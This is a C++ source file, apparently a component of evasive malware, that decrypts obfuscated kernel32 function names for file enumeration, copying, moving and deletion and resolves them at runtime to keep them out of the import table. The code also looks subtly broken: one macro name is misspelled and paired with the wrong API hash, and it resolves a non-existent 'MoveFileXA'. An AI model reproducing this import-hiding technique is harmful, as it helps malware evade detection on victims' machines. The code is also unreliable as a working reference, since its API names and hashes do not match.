#include <FileAPIs.h>
#include <ob_strings.h>

void FileAPIs::init() {
    if (initialized_) return;

    RuntimeAPILoader::init();

    // Deobfuscate and cache APIs from kernel32.dll
    unsigned char createfile_api[] = CREATEFILEA_ENC;
    std::string createfile_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("CreateFileA"), createfile_api, sizeof(createfile_api));

    unsigned char closehandle_api[] = CLOSEHANDLE_ENC;
    std::string closehandle_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("CloseHandle"), closehandle_api, sizeof(closehandle_api));

    unsigned char getlogicaldrives_api[] = GETLOGICATDRIVESTRINGSA_ENC;
    std::string getlogicaldrives_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("GetLogicalDrives"), getlogicaldrives_api, sizeof(getlogicaldrives_api));

    unsigned char findfirstfile_api[] = FINDFIRSTFILEA_ENC;
    std::string findfirstfile_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("FindFirstFileA"), findfirstfile_api, sizeof(findfirstfile_api));

    unsigned char findnextfile_api[] = FINDNEXTFILEA_ENC;
    std::string findnextfile_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("FindNextFileA"), findnextfile_api, sizeof(findnextfile_api));

    unsigned char findclose_api[] = FINDCLOSE_ENC;
    std::string findclose_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("FindClose"), findclose_api, sizeof(findclose_api));

    unsigned char copyfile_api[] = COPYFILEA_ENC;
    std::string copyfile_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("CopyFileA"), copyfile_api, sizeof(copyfile_api));

    unsigned char movefilex_api[] = MOVEFILEXA_ENC;
    std::string movefilex_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("MoveFileXA"), movefilex_api, sizeof(movefilex_api));

    unsigned char deletefile_api[] = DELETEFILEA_ENC;
    std::string deletefile_name = RuntimeAPILoader::deobfuscate_string_cached(
        RuntimeAPILoader::djb2_hash("DeleteFileA"), deletefile_api, sizeof(deletefile_api));

    // Resolve function pointers
    p_CreateFileA_ = RuntimeAPILoader::get_kernel32_api(createfile_name.c_str());
    p_CloseHandle_ = RuntimeAPILoader::get_kernel32_api(closehandle_name.c_str());
    p_GetLogicalDrives_ = RuntimeAPILoader::get_kernel32_api(getlogicaldrives_name.c_str());
    p_FindFirstFileA_ = RuntimeAPILoader::get_kernel32_api(findfirstfile_name.c_str());
    p_FindNextFileA_ = RuntimeAPILoader::get_kernel32_api(findnextfile_name.c_str());
    p_FindClose_ = RuntimeAPILoader::get_kernel32_api(findclose_name.c_str());
    p_CopyFileA_ = RuntimeAPILoader::get_kernel32_api(copyfile_name.c_str());
    p_MoveFileXA_ = RuntimeAPILoader::get_kernel32_api(movefilex_name.c_str());
    p_DeleteFileA_ = RuntimeAPILoader::get_kernel32_api(deletefile_name.c_str());

    initialized_ = true;
}